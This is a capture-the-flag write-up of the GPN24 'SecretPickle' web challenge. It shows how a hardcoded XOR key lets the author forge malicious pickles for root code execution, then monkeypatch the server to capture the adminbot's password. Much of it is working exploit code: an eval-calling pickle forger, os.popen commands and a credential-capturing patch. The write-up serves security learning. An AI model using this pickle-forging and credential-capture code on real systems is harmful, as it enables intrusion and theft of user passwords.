# SecretPickle

**Category:** WEB
**Difficulty:** Medium (235 points, 17 solves)
**Event:** GPN CTF / GPN24
**Files Provided:** `secretpickle-easy.zip`
**Tools Used:** `python3`, `file`, `tar`, `requests`, the standard library `pickle` module, and a spawned challenge instance

## Overview

The description promised encryption nobody could crack: "The only serialization method that I found in the restaurant were Pickles. So I made an encrypted version of it that nobody can crack!" The handout was named `secretpickle-easy.zip`, which is the first hint that this is the gentle sibling of a harder `Secure_Secretpickle`. "Easy" here means the encryption key is hardcoded in the source they handed me. The hard version presumably fixes that. This one I could just read.

The short version: the "encryption" is XOR against a 16-byte constant, applied to a pickle blob with a fixed prefix shaved off. Both the key and the prefix ship in the handout. That makes the whole scheme reversible, which means I can forge any pickle I like, which means `pickle.loads` on the server hands me unauthenticated remote code execution as root. The twist is that the flag isn't on the server at all. It lives on a separate adminbot container as the admin account's password. So the RCE isn't the finish line; it's the tool I use to make the bot walk its password into a server I control.

## Initial Recon

The handout lies about being a zip. `file` calls it a gzip-compressed tar, which is a recurring GPN habit and one I've stopped taking personally.

```bash
file attachments/secretpickle-easy.zip
# -> gzip compressed data (tar inside)
tar xzf attachments/secretpickle-easy.zip
```

Inside are four pieces that run together. From reading the source:

- `server.py` — FastAPI on port 80. The interesting route is `POST /{b64}`, which decodes the path segment through `secretpickle_load()` and dispatches on the resulting dict's `action` field. Actions include `hello` (echoes a name back), `register`, `login`, `whoami`, and `adminbot`.
- `secretpickle.py` — the homemade "encryption."
- `client.py` — runs in the browser under Pyodide (with DOMPurify). It attaches `localStorage.username` and `localStorage.password` to the **top level** of every request payload before encoding it.
- `adminbot.py` — port 3000, same Kubernetes pod, shared network namespace. Drives headless Chromium. Its `BASE_URL` is `http://127.0.0.1:80`, i.e. the server in the same pod.

The serialization scheme is the whole game, so here it is in the terms the source spells out:

```text
PREFIX  = 80049500000000000000007d942800   (proto-4 frame + empty dict + MARK)
XOR_KEY = 77c07f8fd2ae7ad9f5aabc008c79d0d3 (16 bytes, hardcoded)
```

On dump: pickle the object, strip the constant `PREFIX`, XOR the remainder with `XOR_KEY`, base64. On load: base64-decode, XOR with the same key, prepend `PREFIX`, then `pickle.loads`. The prefix is a constant proto-4 frame followed by an empty dict and a MARK opcode, so it's always the same bytes for the dict-shaped payloads the app expects. None of this is secret once you've read the file it's defined in.

## Key Insight

XOR with a fixed, known key is not encryption; it's an encoding. Because I have both the key and the stripped prefix, I can run the load transform backwards: build whatever pickle bytes I want, XOR them with the key, base64 them, and POST the result. The server faithfully reverses my work, prepends the prefix, and feeds the lot to `pickle.loads`.

`pickle.loads` on attacker-controlled bytes is arbitrary code execution by design — that's the entire reputation of the module. The opcodes `GLOBAL`/`STACK_GLOBAL` plus `REDUCE` let me reach `builtins.eval` and call it on a string of my choosing. So the path is: forge a pickle that evals my code, and I'm running as whatever the server runs as. It runs as root.

The second insight only lands after the RCE works: `cat /flag` finds nothing. The flag is the adminbot's password, set from `/flag.txt` on the *bot's* container, and the bot lives behind `127.0.0.1:3000`. The server can reach the bot, but the bot reads its flag into its own browser, not onto the server disk. I have to make the bot deliver the credential to me.

## Exploitation Plan

1. Reimplement the secretpickle load/dump locally using the leaked prefix and key.
2. Forge a pickle whose top object is `eval(<code>)`. Confirm RCE and confirm I'm root.
3. Use an exfil channel I already have: have `eval` return a dict shaped like `{'action':'hello','params':{'name': <output>}}` so the server reflects my output back in its `Hello, ...!` response.
4. Build a persistent exec primitive (state stashed on `builtins`) so server-side state survives across requests.
5. Monkeypatch `server.secretpickle_load` to capture any loaded dict carrying a `password` key.
6. Trigger the `adminbot` action, pointing it at `http://127.0.0.1:80/` — my own (patched) server. The bot registers and logs in as `admin`, and its client appends the admin password (= flag) to the top level of those requests. My patch catches it.
7. Read the captured credential back out via RCE, and cross-check it against the SHA-256 stored in the server's `USERS["admin"]`.

## Walkthrough

### Reversing the "encryption"

The forge primitive is small. The only thing that needs care is the pickle string opcode, which bit me and I'll flag again below.

```python
import pickle, base64, struct

PREFIX  = bytes.fromhex("80049500000000000000007d942800")
XOR_KEY = bytes.fromhex("77c07f8fd2ae7ad9f5aabc008c79d0d3")

def xor(data, key):
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def sp_encode(pickle_body: bytes) -> str:
    # pickle_body is the blob WITHOUT the constant PREFIX
    return base64.b64encode(xor(pickle_body, XOR_KEY)).decode()

def forge_eval(code: str) -> str:
    cb = code.encode()
    if len(cb) < 256:
        str_op = b'\x8c' + bytes([len(cb)]) + cb          # SHORT_BINUNICODE (1-byte len)
    else:
        str_op = b'X' + struct.pack('<I', len(cb)) + cb   # BINUNICODE (4-byte LE len)
    body = (
        b'\x8c\x08builtins\x8c\x04eval'  # push 'builtins', push 'eval'
        b'\x93'                          # STACK_GLOBAL -> builtins.eval
        + str_op                         # push the code string
        + b'\x85'                        # TUPLE1
        + b'R'                           # REDUCE -> eval(code)
        + b'.'                           # STOP
    )
    return sp_encode(body)
```

### Confirming RCE

The cleanest exfil channel is the app's own `hello` action, which echoes `params.name` straight back. So I make `eval` *return* a `hello`-shaped dict and let the server hand me the output.

```python
import requests
BASE = "https://<spawned-instance>.gpn24.ctf.kitctf.de"

code = "{'action':'hello','params':{'name': __import__('os').popen('id').read()}}"
r = requests.post(f"{BASE}/{forge_eval(code)}")
print(r.json())   # -> {"message": "Hello, uid=0(root) gid=0(root) ...!"}
```

Root. Predictable, given a `pickle.loads`, but worth confirming before building anything on top of it.

### A persistent exec primitive

A bare `eval` doesn't keep state between requests, and I want state — somewhere to stash captured credentials and a stable namespace. I park both on `builtins`, which every module shares.

```python
init = """
import builtins
builtins._NS  = {}
builtins._CAP = []
"""
send_eval(init)          # send_eval wraps forge_eval + POST + decode

def pyexec(code):
    return send_eval(f"exec({code!r}, builtins._NS)")
```

A quick check confirms the flag isn't on the server's disk, so the adminbot really is the only route:

```python
pyexec("import glob; builtins._NS['x'] = glob.glob('/flag*')")
# -> []  (nothing on the server filesystem)
```

### Monkeypatching the loader to capture credentials

The bot's browser runs `client.py`, which staples `localStorage.username`/`password` onto the top level of every payload it sends. If I wrap `server.secretpickle_load` so it inspects each decoded dict and records any that carry a `password`, then the moment the bot's client talks to my server I catch the admin password.

```python
patch = """
import server, builtins
_orig = server.secretpickle_load
def _patched(b64):
    result = _orig(b64)
    if isinstance(result, dict) and 'password' in result:
        builtins._CAP.append({'user': result.get('username'),
                              'pass': result.get('password')})
    return result
server.secretpickle_load = _patched
"""
pyexec(patch)
```

### Triggering the adminbot

The server already exposes an `adminbot` action that proxies to `http://127.0.0.1:3000/visit`. I point the bot at my own (now patched) server's index.

```python
code = "{'action':'adminbot','params':{'url':'http://127.0.0.1:80/'}}"
requests.post(f"{BASE}/{forge_eval(code)}")
```

The bot then, in order: registers as `admin` with password = the flag, logs in as `admin`, and visits `http://127.0.0.1:80/` to screenshot it. The register and login requests both go through my patched `secretpickle_load`, carrying the password at the top level, and land in `_CAP`. The screenshot/Chromium step hangs and times out around 30 seconds, but that's fine — the credential-bearing requests fire well before the screenshot stalls. I don't wait for a clean response; I pause a few seconds and read back.

### Reading the capture

```python
code = "{'action':'hello','params':{'name': str(__import__('builtins')._CAP)}}"
r = requests.post(f"{BASE}/{forge_eval(code)}")
print(r.json()["message"])
# -> Hello, [{'user': 'admin', 'pass': 'GPNCTF{...}'}]!
```

There's the flag, as the admin's password.

### Cross-checking against the server hash

Belt and suspenders. The server's `USERS["admin"]["password"]` is a SHA-256 of the same value, so I read it out and confirm the captured plaintext hashes to it.

```python
code = "{'action':'hello','params':{'name': str(__import__('server').USERS)}}"
# USERS["admin"]["password"] == sha256(<captured flag>)
#   == c85826207e4b4976f19aa930c931f0578484cf62b47fcbf4bf020dcc39086caf
```

The captured plaintext hashes to exactly that. Two independent confirmations of the same flag.

## Solve Script

The exploit was modular rather than a single script: a forge/send module plus small patch/trigger/read helpers. The pieces that matter are above — `forge_eval`/`sp_encode` for the primitive, the monkeypatch to install capture, the `adminbot` trigger to make the bot connect, and the `_CAP` read to recover the password. Assembled, the run order is:

```text
1. send init (builtins._NS, builtins._CAP)
2. send patch (wrap server.secretpickle_load to record dicts with a password)
3. trigger adminbot -> http://127.0.0.1:80/
4. wait ~5s
5. read builtins._CAP   -> admin password = flag
6. read server.USERS    -> sha256 cross-check
```

One operational note from the actual solve: I drove the exploit from WSL Ubuntu via PowerShell, because the default Bash sandbox here can't see `D:\`. Inline shell strings passed through `wsl -- bash -c` got their quotes and `$`-vars mangled by PowerShell, so I wrote the Python out to files and ran the files. Not a property of the challenge, just of the box I solved it on.

## Flag Path

Forge a pickle that captures the adminbot's credential and read it back:

1. Forge `eval(...)`-based pickles using the leaked `PREFIX` + `XOR_KEY`.
2. Install the persistent namespace and the `secretpickle_load` capture patch over RCE.
3. Trigger the `adminbot` action at `http://127.0.0.1:80/`.
4. Read `builtins._CAP` — the admin password is the flag.

The flag reads to the effect that the pickle was secret but never secure, which is the description's own joke turned back on it. Actual value redacted:

```text
[flag omitted]
```

## Lessons Learned

Two things worth carrying out of this one. First, "XOR with a hardcoded key" is encoding wearing a costume; the moment the key is in the handout the whole scheme is reversible, and a reversible serialization wrapper over `pickle.loads` is just unauthenticated RCE with extra steps. Second, RCE is not always the objective — here it was the means. The flag never touched the server, so the real solve was recognizing that I had to make the adminbot bring the secret to me, and that the client conveniently attaches its credentials to every outbound request. Follow where the secret actually lives, not where the shell lands.

## Alternatives and Dead Ends

- **`cat /flag` on the server.** Nothing. There is no `/flag` or `/flag.txt` on the server container — the flag is the adminbot's password, on the bot's container only. Filesystem RCE alone doesn't reach it.
- **Pickle string opcode `\x8d`.** I reached for `\x8d` (BINUNICODE8, an *8*-byte length field) with a 4-byte length for payloads over 255 bytes, and got "pickle data was truncated" plus intermittent failures while `pickle.loads` read garbage as the length. Correct opcodes: `\x8c` (SHORT_BINUNICODE, 1-byte len, strings ≤ 255 bytes) and `X` (BINUNICODE, 4-byte LE) for anything longer.
- **Corrupted server state.** A malformed forged pickle can leave the server's globals in a broken state, after which responses go flaky or 500. The fix is just to spawn a fresh instance; they expire in roughly 30 minutes regardless, so re-pointing `BASE` is part of the routine.
- **Waiting on a clean `adminbot` response.** The bot's screenshot step times out around 30 seconds. Waiting for it is wasted time — the register/login requests that carry the password land first, so a short pause then a `_CAP` read is all that's needed.
